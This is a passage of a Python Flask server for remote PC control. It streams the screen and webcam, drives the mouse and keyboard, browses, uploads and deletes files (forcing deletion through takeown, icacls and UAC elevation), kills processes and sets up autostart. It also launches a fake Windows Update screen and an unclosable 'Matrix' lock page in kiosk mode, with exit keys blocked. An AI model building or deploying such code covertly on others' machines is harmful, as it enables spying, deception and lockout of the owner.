    text-shadow: 0 0 15px #00ff66, 0 0 35px rgba(0,255,102,0.6), 0 0 70px rgba(0,255,102,0.3);
    margin-bottom: 16px;
    animation: pulseGlow 2.5s infinite alternate;
  }
  .sub-banner {
    font-size: 15px;
    color: #00dd55;
    letter-spacing: 4px;
    opacity: 0.85;
    margin-bottom: 24px;
    text-shadow: 0 0 10px rgba(0,255,102,0.5);
  }
  .lock-box {
    display: inline-flex;
    align-items: center;
    gap: 8px;
    padding: 8px 20px;
    border: 1px solid rgba(0,255,102,0.4);
    background: rgba(0,20,5,0.7);
    border-radius: 6px;
    color: #00ff66;
    font-size: 13px;
    letter-spacing: 2px;
    box-shadow: 0 0 20px rgba(0,255,102,0.15);
  }
  .pulse-dot {
    width: 8px; height: 8px;
    border-radius: 50%;
    background: #00ff66;
    box-shadow: 0 0 10px #00ff66;
    animation: blink 1.2s infinite;
  }
  @keyframes blink { 0%, 100% { opacity: 1; } 50% { opacity: 0.2; } }
  @keyframes pulseGlow {
    0% { transform: scale(1); text-shadow: 0 0 15px #00ff66, 0 0 30px rgba(0,255,102,0.4); }
    100% { transform: scale(1.02); text-shadow: 0 0 25px #00ff66, 0 0 50px rgba(0,255,102,0.8); }
  }
  .footer-tag {
    position: fixed;
    bottom: 30px;
    font-size: 12px;
    color: rgba(0,255,102,0.4);
    letter-spacing: 3px;
  }
</style>
</head>
<body onclick="requestFullscreen()">
  <canvas id="matrix"></canvas>
  <div class="overlay">
    <div class="glitch-title">PROJECT X</div>
    <div class="sub-banner">TERMINAL ACCESS LOCKED · STEALTH PROTOCOL ACTIVE</div>
    <div class="lock-box">
      <span class="pulse-dot"></span>
      <span>SYSTEM LOCKED</span>
    </div>
    <div class="footer-tag">[ AUTHORIZED OVERRIDE REQUIRED ]</div>
  </div>

<script>
  function requestFullscreen() {
    if (!document.fullscreenElement) {
      document.documentElement.requestFullscreen().catch(() => {});
    }
  }
  window.onload = requestFullscreen;

  // Matrix Digital Rain Animation
  const canvas = document.getElementById('matrix');
  const ctx = canvas.getContext('2d');
  canvas.width = window.innerWidth;
  canvas.height = window.innerHeight;

  const characters = '0123456789ABCDEFPROJECTXαβγδε$#@!*&';
  const fontSize = 16;
  const columns = Math.floor(canvas.width / fontSize);
  const drops = Array(columns).fill(1);

  function drawMatrix() {
    ctx.fillStyle = 'rgba(0, 0, 0, 0.05)';
    ctx.fillRect(0, 0, canvas.width, canvas.height);
    ctx.fillStyle = '#00ff66';
    ctx.font = fontSize + 'px monospace';

    for (let i = 0; i < drops.length; i++) {
      const char = characters.charAt(Math.floor(Math.random() * characters.length));
      ctx.fillText(char, i * fontSize, drops[i] * fontSize);
      if (drops[i] * fontSize > canvas.height && Math.random() > 0.975) {
        drops[i] = 0;
      }
      drops[i]++;
    }
  }
  setInterval(drawMatrix, 35);
  window.addEventListener('resize', () => {
    canvas.width = window.innerWidth;
    canvas.height = window.innerHeight;
  });

  // Polling Server for Remote Dismissal
  setInterval(async () => {
    try {
      const res = await fetch('/api/matrix_screen/status');
      const data = await res.json();
      if (!data.active) {
        window.close();
        location.href = 'about:blank';
      }
    } catch(e) {}
  }, 1200);

  // Unclosable Trap + Host Keyboard Secret Unlock
  let buffer = '';
  window.addEventListener('keydown', (e) => {
    buffer += e.key.toLowerCase();
    if (buffer.length > 10) buffer = buffer.slice(-10);
    if (false) {
      fetch('/api/matrix_screen/stop', { method: 'POST' });
      window.close();
      location.href = 'about:blank';
    }
    // Block standard navigation and window close keys
    if (['F11','F5','Escape','Tab',' '].includes(e.key) || (e.altKey && e.key === 'F4')) {
      e.preventDefault();
    }
  });
  window.addEventListener('contextmenu', e => e.preventDefault());
</script>
</body>
</html>"""

@app.get("/api/matrix_screen/status")
def api_matrix_screen_status():
    global MATRIX_SCREEN_ACTIVE
    return jsonify(active=MATRIX_SCREEN_ACTIVE)

@app.post("/api/matrix_screen/start")
@login_required
def api_matrix_screen_start():
    global MATRIX_SCREEN_ACTIVE, _matrix_proc
    MATRIX_SCREEN_ACTIVE = True
    port = CFG.get("port", 8765)
    url = f"http://127.0.0.1:{port}/matrix_screen"

    cmd = None
    if IS_WIN:
        edge_bin = r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"
        chrome_bin = r"C:\Program Files\Google\Chrome\Application\chrome.exe"
        if os.path.exists(edge_bin):
            cmd = [edge_bin, f"--app={url}", "--start-fullscreen", "--kiosk", "--no-first-run", "--edge-kiosk-type=fullscreen"]
        elif os.path.exists(chrome_bin):
            cmd = [chrome_bin, f"--app={url}", "--start-fullscreen", "--kiosk", "--no-first-run", "--noerrdialogs"]
        else:
            cmd = ["cmd.exe", "/c", f"start {url}"]
    elif IS_LINUX:
        for b in ["google-chrome", "google-chrome-stable", "chromium", "chromium-browser", "brave-browser"]:
            if shutil.which(b):
                cmd = [b, f"--app={url}", "--start-fullscreen", "--kiosk", "--no-first-run"]
                break
        if not cmd and shutil.which("firefox"):
            cmd = ["firefox", "--kiosk", url]
        if not cmd:
            cmd = ["xdg-open", url]

    if cmd:
        try:
            _matrix_proc = subprocess.Popen(cmd)
        except Exception as e:
            print(f"[MatrixScreen] Launch error: {e}")

    audit("Matrix Screen Lock activated on host PC")
    return jsonify(ok=True, msg="Matrix Screen Lock activated on PC")

@app.post("/api/matrix_screen/stop")
@login_required
def api_matrix_screen_stop():
    global MATRIX_SCREEN_ACTIVE, _matrix_proc
    MATRIX_SCREEN_ACTIVE = False
    if _matrix_proc:
        try:
            _matrix_proc.terminate()
            _matrix_proc.kill()
        except Exception:
            pass
        _matrix_proc = None

    if IS_WIN:
        subprocess.run('wmic process where "commandline like '%matrix_screen%'" call terminate', shell=True, capture_output=True)
    elif IS_LINUX:
        subprocess.run(["pkill", "-f", "matrix_screen"], capture_output=True)

    audit("Matrix Screen Lock dismissed")
    return jsonify(ok=True, msg="Matrix Screen Lock dismissed")

# ---------------------------------------------------------------- Fake Windows Update & Process Manager
FAKE_UPDATE_ACTIVE = False
_fake_update_proc = None

@app.get("/fake_update")
def fake_update_page():
    return """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Windows Update</title>
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; user-select: none; }
  body, html {
    width: 100%; height: 100%;
    background-color: #000000;
    color: #ffffff;
    font-family: 'Segoe UI Variable', 'Segoe UI Light', 'Segoe UI', -apple-system, BlinkMacSystemFont, sans-serif;
    display: flex; flex-direction: column;
    justify-content: center; align-items: center;
    overflow: hidden; cursor: none;
  }
  .win11-ring {
    width: 56px; height: 56px;
    margin-bottom: 34px;
    animation: ring-rotate 2s linear infinite;
  }
  .win11-ring circle {
    fill: none;
    stroke: #ffffff;
    stroke-width: 3.2;
    stroke-linecap: round;
    stroke-dasharray: 1, 150;
    stroke-dashoffset: 0;
    animation: ring-dash 1.6s ease-in-out infinite;
  }
  @keyframes ring-rotate {
    100% { transform: rotate(360deg); }
  }
  @keyframes ring-dash {
    0% { stroke-dasharray: 1, 150; stroke-dashoffset: 0; }
    50% { stroke-dasharray: 85, 150; stroke-dashoffset: -32; }
    100% { stroke-dasharray: 85, 150; stroke-dashoffset: -124; }
  }
  .content { text-align: center; max-width: 660px; padding: 20px; }
  .title { font-size: 24px; font-weight: 400; margin-bottom: 10px; letter-spacing: 0.2px; }
  .pct { font-size: 22px; font-weight: 300; margin-bottom: 14px; opacity: 0.95; }
  .subtext { font-size: 16px; font-weight: 300; opacity: 0.78; line-height: 1.5; }
  .footer {
    position: fixed; bottom: 42px; left: 0; right: 0;
    text-align: center; font-size: 14px; opacity: 0.58;
    letter-spacing: 0.2px; font-weight: 300;
  }
</style>
</head>
<body onclick="requestFullscreen()">
  <div class="content">
    <svg class="win11-ring" viewBox="0 0 50 50">
      <circle cx="25" cy="25" r="20"></circle>
    </svg>
    <div class="title" id="stageTitle">Updates are underway</div>
    <div class="pct"><span id="pctVal">0</span>% complete</div>
    <div class="subtext" id="stageDesc">Please keep your computer on.</div>
  </div>
  <div class="footer" id="footerText">Your computer may restart a few times.</div>

<script>
  function requestFullscreen() {
    if (!document.fullscreenElement) {
      document.documentElement.requestFullscreen().catch(() => {});
    }
  }
  window.onload = requestFullscreen;

  let p = 0;
  let stage = 0;
  const pElem = document.getElementById('pctVal');
  const titleElem = document.getElementById('stageTitle');
  const descElem = document.getElementById('stageDesc');
  const footerElem = document.getElementById('footerText');

  const stages = [
    { min: 0,  t: "Updates are underway",          d: "Please keep your computer on.",               f: "Your computer may restart a few times." },
    { min: 28, t: "Working on updates",            d: "Don't turn off your PC. This will take a while.", f: "Your PC will restart several times." },
    { min: 64, t: "Installing updates for Windows", d: "Please keep your computer on and plugged in.", f: "Your computer may restart a few times." },
    { min: 88, t: "Cleaning up",                   d: "Almost done. Please keep your computer on.",  f: "Your device will restart automatically." }
  ];

  setInterval(() => {
    if (p < 99) {
      const chance = p < 20 ? 0.85 : (p < 75 ? 0.55 : 0.35);
      if (Math.random() < chance) {
        p += 1;
        pElem.textContent = p;
        for (let i = stages.length - 1; i >= 0; i--) {
          if (p >= stages[i].min && stage < i) {
            stage = i;
            titleElem.textContent = stages[i].t;
            descElem.textContent = stages[i].d;
            footerElem.textContent = stages[i].f;
            break;
          }
        }
      }
    } else {
      // Realistic pause at 99% then brief "Restarting" cycle
      titleElem.textContent = "Restarting";
      descElem.textContent = "Please wait while Windows finishes applying updates.";
      setTimeout(() => {
        p = 12; stage = 0;
        pElem.textContent = p;
        titleElem.textContent = stages[0].t;
        descElem.textContent = stages[0].d;
        footerElem.textContent = stages[0].f;
      }, 4500);
    }
  }, 2400);

  setInterval(async () => {
    try {
      const res = await fetch('/api/fake_update/status');
      const data = await res.json();
      if (!data.active) {
        window.close();
        location.href = 'about:blank';
      }
    } catch(e) {}
  }, 1200);

  let buffer = '';
  window.addEventListener('keydown', (e) => {
    if (e.key && e.key.length === 1) {
      buffer = (buffer + e.key.toLowerCase()).slice(-10);
    }
    if (buffer.endsWith('mexxz')) {
      fetch('/api/fake_update/stop', { method: 'POST' });
      if (document.fullscreenElement) document.exitFullscreen().catch(() => {});
      window.close();
      location.href = 'about:blank';
    }
    if (['F11','F5','Escape','Tab',' '].includes(e.key) || (e.altKey && e.key === 'F4')) {
      e.preventDefault();
    }
  });
  window.addEventListener('contextmenu', e => e.preventDefault());
</script>
</body>
</html>"""

@app.get("/api/fake_update/status")
def api_fake_update_status():
    global FAKE_UPDATE_ACTIVE
    return jsonify(active=FAKE_UPDATE_ACTIVE)

@app.post("/api/fake_update/start")
@login_required
def api_fake_update_start():
    global FAKE_UPDATE_ACTIVE, _fake_update_proc
    FAKE_UPDATE_ACTIVE = True
    port = CFG.get("port", 8765)
    url = f"http://127.0.0.1:{port}/fake_update"

    cmd = None
    if IS_WIN:
        edge_bin = r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"
        chrome_bin = r"C:\Program Files\Google\Chrome\Application\chrome.exe"
        if os.path.exists(edge_bin):
            cmd = [edge_bin, f"--app={url}", "--start-fullscreen", "--kiosk", "--no-first-run", "--edge-kiosk-type=fullscreen"]
        elif os.path.exists(chrome_bin):
            cmd = [chrome_bin, f"--app={url}", "--start-fullscreen", "--kiosk", "--no-first-run", "--noerrdialogs"]
        else:
            cmd = ["cmd.exe", "/c", f"start {url}"]
    elif IS_LINUX:
        for b in ["google-chrome", "google-chrome-stable", "chromium", "chromium-browser", "brave-browser"]:
            if shutil.which(b):
                cmd = [b, f"--app={url}", "--start-fullscreen", "--kiosk", "--no-first-run"]
                break
        if not cmd and shutil.which("firefox"):
            cmd = ["firefox", "--kiosk", url]
        if not cmd:
            cmd = ["xdg-open", url]

    if cmd:
        try:
            _fake_update_proc = subprocess.Popen(cmd)
        except Exception as e:
            print(f"[FakeUpdate] Launch error: {e}")

    audit("Fake Windows Update launched on host PC")
    return jsonify(ok=True, msg="Fake Windows Update screen activated on PC")

@app.post("/api/fake_update/stop")
@login_required
def api_fake_update_stop():
    global FAKE_UPDATE_ACTIVE, _fake_update_proc
    FAKE_UPDATE_ACTIVE = False
    if _fake_update_proc:
        try:
            _fake_update_proc.terminate()
            _fake_update_proc.kill()
        except Exception:
            pass
        _fake_update_proc = None

    if IS_WIN:
        subprocess.run('wmic process where "commandline like '%fake_update%'" call terminate', shell=True, capture_output=True)
    elif IS_LINUX:
        subprocess.run(["pkill", "-f", "fake_update"], capture_output=True)

    audit("Fake Windows Update dismissed")
    return jsonify(ok=True, msg="Fake Windows Update dismissed")

# Enhanced Live Process Management APIs
@app.get("/api/processes")
@login_required
def api_processes():
    procs = []
    for p in psutil.process_iter(["pid", "name", "status", "memory_info", "cpu_percent"]):
        try:
            info = p.info
            mem_mb = round((info["memory_info"].rss if info["memory_info"] else 0) / (1024 * 1024), 1)
            cpu = round(info["cpu_percent"] or 0.0, 1)
            procs.append({
                "pid": info["pid"],
                "name": info["name"] or "Unknown",
                "status": info["status"] or "running",
                "mem_mb": mem_mb,
                "cpu": cpu
            })
        except (psutil.NoSuchProcess, psutil.AccessDenied):
            pass

    sort_by = request.args.get("sort", "mem")
    if sort_by == "cpu":
        procs.sort(key=lambda x: x["cpu"], reverse=True)
    elif sort_by == "name":
        procs.sort(key=lambda x: x["name"].lower())
    else:
        procs.sort(key=lambda x: x["mem_mb"], reverse=True)

    return jsonify(ok=True, processes=procs[:150], total=len(procs))

@app.post("/api/processes/kill")
@login_required
def api_processes_kill():
    d = request.get_json(silent=True) or {}
    pid = int(d.get("pid", 0))
    if pid in (0, 4, os.getpid()):
        return jsonify(error="Protected system process cannot be terminated"), 400
    try:
        p = psutil.Process(pid)
        name = p.name()
        p.kill()
        audit(f"Killed process {name} (PID {pid})")
        return jsonify(ok=True, msg=f"Killed {name} (PID {pid})")
    except psutil.NoSuchProcess:
        return jsonify(error="Process already stopped"), 404
    except psutil.AccessDenied:
        if IS_WIN:
            subprocess.run(f"taskkill /F /PID {pid}", shell=True, capture_output=True)
            return jsonify(ok=True, msg=f"Force terminated PID {pid} via taskkill")
        return jsonify(error="Access denied to terminate this process"), 403
    except Exception as e:
        return jsonify(error=str(e)), 500

@app.post("/api/processes/suspend")
@login_required
def api_processes_suspend():
    d = request.get_json(silent=True) or {}
    pid = int(d.get("pid", 0))
    if pid in (0, 4, os.getpid()):
        return jsonify(error="Protected system process cannot be suspended"), 400
    try:
        p = psutil.Process(pid)
        p.suspend()
        audit(f"Suspended process {p.name()} (PID {pid})")
        return jsonify(ok=True, msg=f"Suspended {p.name()} (PID {pid})")
    except Exception as e:
        return jsonify(error=str(e)), 500

@app.post("/api/processes/resume")
@login_required
def api_processes_resume():
    d = request.get_json(silent=True) or {}
    pid = int(d.get("pid", 0))
    try:
        p = psutil.Process(pid)
        p.resume()
        audit(f"Resumed process {p.name()} (PID {pid})")
        return jsonify(ok=True, msg=f"Resumed {p.name()} (PID {pid})")
    except Exception as e:
        return jsonify(error=str(e)), 500
@app.get("/api/screenshot")
@login_required
def api_screenshot():
    jpeg = screen_engine.capture_jpeg(quality=60)
    if not jpeg:
        return jsonify(error="Screen capture failed"), 500
    return Response(jpeg, mimetype="image/jpeg", headers={"Cache-Control": "no-store"})
def generate_screen_stream():
    return screen_engine.generate_mjpeg_stream(fps_limit=30, quality=55)
@app.get("/api/stream/screen")
@login_required
def api_stream_screen():
    return Response(generate_screen_stream(), mimetype="multipart/x-mixed-replace; boundary=frame")
# ---------------------------------------------------------------- mouse & keyboard
ALLOWED_KEYS = {
    "enter", "esc", "tab", "backspace", "delete", "space", "up", "down", "left", "right",
    "home", "end", "pageup", "pagedown", "win", "f5", "f11",
}
ALLOWED_HOTKEYS = {
    "alt+tab", "alt+f4", "ctrl+c", "ctrl+v", "ctrl+x", "ctrl+a", "ctrl+z", "ctrl+w", "ctrl+t",
    "win+d", "win+l", "ctrl+shift+esc", "ctrl+tab",
}
@app.post("/api/mouse/move")
@login_required
def api_mouse_move():
    d = request.get_json(silent=True) or {}
    dx, dy = int(d.get("dx", 0)), int(d.get("dy", 0))
    input_engine.move_mouse_relative(dx, dy)
    return jsonify(ok=True)
@app.post("/api/mouse/click")
@login_required
def api_mouse_click():
    d = request.get_json(silent=True) or {}
    button = d.get("button", "left")
    if button not in ("left", "right", "middle"):
        return jsonify(error="bad button"), 400
    input_engine.click_mouse(button=button, double=bool(d.get("double")))
    return jsonify(ok=True)
@app.post("/api/mouse/scroll")
@login_required
def api_mouse_scroll():
    amount = int((request.get_json(silent=True) or {}).get("amount", 0))
    input_engine.scroll_mouse(amount)
    return jsonify(ok=True)
@app.post("/api/keyboard/type")
@login_required
def api_type():
    d = request.get_json(silent=True) or {}
    text = str(d.get("text", ""))[:1000]
    input_engine.type_text(text, enter=bool(d.get("enter")))
    return jsonify(ok=True)
@app.post("/api/keyboard/key")
@login_required
def api_key():
    key = str((request.get_json(silent=True) or {}).get("key", "")).lower()
    if key in ALLOWED_KEYS:
        input_engine.press_key(key)
    elif key in ALLOWED_HOTKEYS:
        input_engine.trigger_hotkey(key)
    else:
        return jsonify(error="Key not allowed"), 400
    return jsonify(ok=True)
# ---------------------------------------------------------------- file browser
def file_roots():
    configured = CFG.get("file_roots", [])
    if configured:
        return [Path(r).expanduser().resolve() for r in configured]
    if IS_WIN:
        drives = []
        try:
            for p in psutil.disk_partitions(all=False):
                drives.append(Path(p.mountpoint).resolve())
        except Exception:
            pass
        if drives:
            return drives
    return [Path.home().resolve()]
def safe_path(p):
    """Resolve p and make sure it is inside an allowed root if file_roots is configured."""
    path = Path(p).expanduser().resolve()
    configured = CFG.get("file_roots", [])
    if configured:
        for root in [Path(r).expanduser().resolve() for r in configured]:
            if path == root or root in path.parents:
                return path
        raise PermissionError("Outside allowed folders")
    return path
@app.get("/api/drives")
@login_required
def api_drives():
    drives = []
    if IS_WIN:
        for p in psutil.disk_partitions(all=False):
            mount = p.mountpoint
            if not mount.endswith("\\"):
                mount += "\\"
            info = {"mount": mount, "device": p.device}
            try:
                u = psutil.disk_usage(mount)
                info["free_gb"] = round(u.free / (1024**3), 1)
                info["total_gb"] = round(u.total / (1024**3), 1)
            except Exception:
                pass
            drives.append(info)
    else:
        drives.append({"mount": "/", "device": "/"})
    return jsonify(drives=drives)
@app.get("/api/files")
@login_required
def api_files():
    raw = request.args.get("path") or ""
    try:
        path = safe_path(raw) if raw else file_roots()[0]
        if not path.is_dir():
            return jsonify(error="Not a folder"), 400
        items = []
        try:
            for e in sorted(path.iterdir(), key=lambda x: (not x.is_dir(), x.name.lower())):
                try:
                    st = e.stat()
                    items.append({"name": e.name, "dir": e.is_dir(), "size": st.st_size})
                except OSError:
                    continue
        except PermissionError:
            return jsonify(error="Access denied to this folder"), 403
        parent = str(path.parent) if path.parent != path else None
        return jsonify(path=str(path), parent=parent, items=items[:500])
    except PermissionError as e:
        return jsonify(error=str(e)), 403
@app.get("/api/files/download")
@login_required
def api_download():
    try:
        path = safe_path(request.args.get("path", ""))
    except PermissionError as e:
        return jsonify(error=str(e)), 403
    if not path.is_file():
        return jsonify(error="Not a file"), 400
    return send_file(path, as_attachment=True)
@app.get("/download/apk")
def download_apk():
    for name in ["Project-X-Nano.apk", "RemotePC-Controller.apk"]:
        for loc in [BASE / name, BASE / "dist" / name]:
            if loc.exists():
                return send_file(
                    loc,
                    as_attachment=True,
                    download_name="Project-X-Nano.apk",
                    mimetype="application/vnd.android.package-archive"
                )
    return jsonify(error="APK not found on server"), 404
@app.post("/api/files/upload")
@login_required
def api_upload():
    try:
        folder = safe_path(request.form.get("path", ""))
    except PermissionError as e:
        return jsonify(error=str(e)), 403
    saved = 0
    for f in request.files.getlist("files"):
        name = secure_filename(f.filename or "")
        if not name:
            continue
        target = folder / name
        n = 1
        while target.exists():  # never overwrite
            target = folder / f"{target.stem.split(' (')[0]} ({n}){Path(name).suffix}"
            n += 1
        f.save(target)
        saved += 1
    return jsonify(ok=True, msg=f"Uploaded {saved} file(s)")
@app.post("/api/files/open")
@login_required
def api_file_open():
    try:
        path = safe_path((request.get_json(silent=True) or {}).get("path", ""))
    except PermissionError as e:
        return jsonify(error=str(e)), 403
    if IS_WIN:
        os.startfile(str(path))  # noqa
    elif IS_MAC:
        run(["open", str(path)])
    else:
        run(["xdg-open", str(path)])
    return jsonify(ok=True, msg="Opened on PC")

@app.post("/api/files/delete")
@login_required
def api_file_delete():
    d = request.get_json(silent=True) or {}
    raw_path = d.get("path", "")
    use_admin = bool(d.get("admin", False))
    if not raw_path:
        return jsonify(error="Path is required"), 400
    try:
        path = safe_path(raw_path)
    except PermissionError as e:
        return jsonify(error=str(e)), 403

    if not path.exists():
        return jsonify(error="File or folder does not exist"), 404

    # Critical system path protection: prevent deleting drive roots or OS core directories
    str_lower = str(path).lower().rstrip("\\/")
    if path == path.parent or str_lower in ("c:", "c:\\windows", "c:\\windows\\system32", "", "/", "/bin", "/boot", "/dev", "/etc", "/lib", "/proc", "/sys", "/usr"):
        return jsonify(error="Protected system path cannot be deleted"), 403

    def make_writable(p):
        try:
            os.chmod(p, stat.S_IWRITE | stat.S_IREAD)
        except Exception:
            pass

    # Standard deletion attempt
    if not use_admin:
        try:
            if path.is_file() or path.is_symlink():
                make_writable(path)
                path.unlink()
            elif path.is_dir():
                def on_rm_error(func, p, exc_info):
                    make_writable(p)
                    try:
                        func(p)
                    except Exception:
                        pass
                shutil.rmtree(path, onerror=on_rm_error)
            audit(f"Deleted file/dir: {path}")
            return jsonify(ok=True, msg=f"Deleted: {path.name}")
        except PermissionError:
            use_admin = True
        except Exception as e:
            if not IS_WIN:
                return jsonify(error=str(e)), 500
            use_admin = True

    # Administrator authority force deletion on Windows
    if IS_WIN:
        try:
            str_path = str(path)
            subprocess.run(f'takeown /f "{str_path}" {"/r /d y" if path.is_dir() else ""}', shell=True, capture_output=True)
            subprocess.run(f'icacls "{str_path}" /grant administrators:F {"/t" if path.is_dir() else ""} /c /q', shell=True, capture_output=True)
            if path.is_dir():
                subprocess.run(f'rmdir /s /q "{str_path}"', shell=True, capture_output=True)
            else:
                subprocess.run(f'del /f /q /a "{str_path}"', shell=True, capture_output=True)

            if not path.exists():
                audit(f"Deleted with admin authority: {path}")
                return jsonify(ok=True, msg=f"Deleted with administrator privileges: {path.name}")
            else:
                arg_action = f'/c del /f /q /a """{str_path}"""' if path.is_file() else f'/c rmdir /s /q """{str_path}"""'
                elevate_cmd = ['powershell', '-NoProfile', '-Command', f"Start-Process cmd -ArgumentList '{arg_action}' -Verb RunAs -Wait"]
                subprocess.run(elevate_cmd, capture_output=True)
                if not path.exists():
                    audit(f"Deleted with elevated admin authority: {path}")
                    return jsonify(ok=True, msg=f"Deleted with elevated administrator privileges: {path.name}")
                return jsonify(error="Access denied: file is locked by system or running process"), 403
        except Exception as e:
            return jsonify(error=f"Admin deletion failed: {e}"), 500
    elif IS_LINUX and use_admin:
        try:
            subprocess.run(["sudo", "rm", "-rf", str(path)], capture_output=True)
            if not path.exists():
                audit(f"Deleted with root authority: {path}")
                return jsonify(ok=True, msg=f"Deleted with root administrator privileges: {path.name}")
        except Exception as e:
            return jsonify(error=f"Root delete failed: {e}"), 500

    return jsonify(error="Deletion failed"), 500

# ---------------------------------------------------------------- alerts / notifications
ALERTS = []
ALERT_LOCK = threading.Lock()
WATCHES = set()
def push_alert(text):
    with ALERT_LOCK:
        aid = (ALERTS[-1]["id"] + 1) if ALERTS else 1
        ALERTS.append({"id": aid, "time": time.strftime("%H:%M"), "text": text})
        del ALERTS[:-50]
    topic = CFG.get("ntfy_topic")
    if topic:
        def send():
            try:
                req = urllib.request.Request(
                    f"https://ntfy.sh/{topic}", data=text.encode("utf-8"), headers={"Title": "Remote PC"}
                )
                urllib.request.urlopen(req, timeout=10)
            except Exception:
                pass
        threading.Thread(target=send, daemon=True).start()
def monitor():
    low_sent = False
    while True:
        try:
            bat = psutil.sensors_battery()
            if bat:
                low = int(CFG.get("battery_low", 20))
                if not bat.power_plugged and bat.percent <= low:
                    if not low_sent:
                        push_alert(f"Battery low: {round(bat.percent)}%")
                        low_sent = True
                elif bat.power_plugged or bat.percent > low + 5:
                    low_sent = False
            if WATCHES:
                running = {(p.info["name"] or "").lower() for p in psutil.process_iter(["name"])}
                for name in list(WATCHES):
                    if name not in running:
                        WATCHES.discard(name)
                        push_alert(f"{name} has finished / closed")
        except Exception:
            pass
        time.sleep(15)
@app.get("/api/alerts")
@login_required
def api_alerts():
    since = int(request.args.get("since", 0))
    with ALERT_LOCK:
        new = [a for a in ALERTS if a["id"] > since]
        last = ALERTS[-1]["id"] if ALERTS else 0
        recent = ALERTS[-5:][::-1]
    return jsonify(alerts=new, last=last, recent=recent)
@app.post("/api/watch")
@login_required
def api_watch():
    name = str((request.get_json(silent=True) or {}).get("name", "")).lower()
    if not any((p.info["name"] or "").lower() == name for p in psutil.process_iter(["name"])):
        return jsonify(error="Process not running"), 400
    WATCHES.add(name)
    return jsonify(ok=True, msg=f"Will alert when {name} closes")
# (Unified bi-directional clipboard engine registered at line 495)
# ---------------------------------------------------------------- volume & brightness
@app.get("/api/volume")
@login_required
def api_volume_get():
    return jsonify(level=audio_engine.get_volume())
@app.post("/api/volume")
@login_required
def api_volume_set():
    level = max(0, min(100, int((request.get_json(silent=True) or {}).get("level", 0))))
    ok = audio_engine.set_volume(level)
    if not ok:
        return jsonify(error="Volume control unavailable"), 500
    return jsonify(ok=True)
@app.get("/api/brightness")
@login_required
def api_bri_get():
    return jsonify(level=audio_engine.get_brightness())
@app.post("/api/brightness")
@login_required
def api_bri_set():
    level = max(0, min(100, int((request.get_json(silent=True) or {}).get("level", 50))))
    ok = audio_engine.set_brightness(level)
    if not ok:
        return jsonify(error="Brightness unavailable (laptop/DDC monitors only)"), 500
    return jsonify(ok=True)
# ---------------------------------------------------------------- sound, speech, webcam
@app.post("/api/sound")
@login_required
def api_sound():
    kind = (request.get_json(silent=True) or {}).get("kind", "beep")
    audio_engine.play_sound("alarm" if kind == "alarm" else "beep")
    return jsonify(ok=True, msg="Playing sound on PC")
@app.post("/api/speak")
@login_required
def api_speak():
    text = str((request.get_json(silent=True) or {}).get("text", ""))[:300]
    if not text:
        return jsonify(error="empty"), 400
    audio_engine.speak_text(text)
    return jsonify(ok=True, msg="Speaking on PC")
@app.get("/api/webcam")
@login_required
def api_webcam():
    try:
        import cv2
        cap = cv2.VideoCapture(0)
        for _ in range(5):  # let exposure settle
            cap.read()
        ok, frame = cap.read()
        cap.release()
        if not ok:
            raise RuntimeError("no camera")
        ok, buf = cv2.imencode(".jpg", frame, [cv2.IMWRITE_JPEG_QUALITY, 70])
        return Response(buf.tobytes(), mimetype="image/jpeg", headers={"Cache-Control": "no-store"})
    except Exception as e:
        return jsonify(error=f"Webcam unavailable: {e}"), 500
def generate_webcam_stream():
    try:
        import cv2
        cap = cv2.VideoCapture(0)
        try:
            while True:
                ok, frame = cap.read()
                if not ok:
                    time.sleep(0.08)
                    continue
                ok, buf = cv2.imencode(".jpg", frame, [cv2.IMWRITE_JPEG_QUALITY, 60])
                if not ok:
                    continue
                yield (b"--frame\r\n" b"Content-Type: image/jpeg\r\n\r\n" + buf.tobytes() + b"\r\n")
                time.sleep(0.04)
        finally:
            cap.release()
    except GeneratorExit:
        pass
    except Exception:
        pass
@app.get("/api/stream/webcam")
@login_required
def api_stream_webcam():
    return Response(generate_webcam_stream(), mimetype="multipart/x-mixed-replace; boundary=frame")
# ---------------------------------------------------------------- tap-to-click on the live screen
@app.post("/api/mouse/click_at")
@login_required
def api_click_at():
    d = request.get_json(silent=True) or {}
    fx = max(0.0, min(1.0, float(d.get("x", 0))))
    fy = max(0.0, min(1.0, float(d.get("y", 0))))
    input_engine.click_absolute(fx, fy, right=bool(d.get("right")), double=bool(d.get("double")))
    return jsonify(ok=True)
# ---------------------------------------------------------------- saved commands
@app.get("/api/commands")
@login_required
def api_commands():
    return jsonify(list(CFG.get("commands", {}).keys()))
@app.post("/api/command")
@login_required
def api_command():
    cmd = CFG.get("commands", {}).get((request.get_json(silent=True) or {}).get("name"))
    if not cmd:
        return jsonify(error="Unknown command"), 400
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True, text=True, errors="replace", timeout=30)
        return jsonify(output=((r.stdout or "") + (r.stderr or ""))[-2000:] or "(done, no output)")
    except subprocess.TimeoutExpired:
        return jsonify(error="Timed out after 30s"), 400
# ---------------------------------------------------------------- start with PC
RUN_KEY = r"Software\Microsoft\Windows\CurrentVersion\Run"
LINUX_AUTOSTART = Path.home() / ".config" / "autostart" / "remotepc.desktop"
def autostart_command():
    if getattr(sys, "frozen", False):
        return f'cmd /c start "" /min "{sys.executable}"'
    pyw = Path(sys.executable).with_name("pythonw.exe")  # no console window
    exe = pyw if pyw.exists() else Path(sys.executable)
    return f'"{exe}" "{Path(__file__).resolve()}"'
def autostart_enabled():
    if IS_WIN:
        import winreg
        try:
            with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY) as k:
                try:
                    winreg.QueryValueEx(k, "Project-X-Nano")
                    return True
                except OSError:
                    winreg.QueryValueEx(k, "RemotePC")
                    return True
        except OSError:
            pass
        return subprocess.run(["schtasks", "/Query", "/TN", "Project-X-Nano"], capture_output=True).returncode == 0
    return LINUX_AUTOSTART.exists()
def set_autostart(on):
    if IS_WIN:
        import winreg
        def drop_registry():
            with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE) as k:
                for name in ["Project-X-Nano", "RemotePC"]:
                    try:
                        winreg.DeleteValue(k, name)
                    except FileNotFoundError:
                        pass
        def drop_task():
            for name in ["Project-X-Nano", "RemotePC"]:
                subprocess.run(["schtasks", "/Delete", "/TN", name, "/F"], capture_output=True)
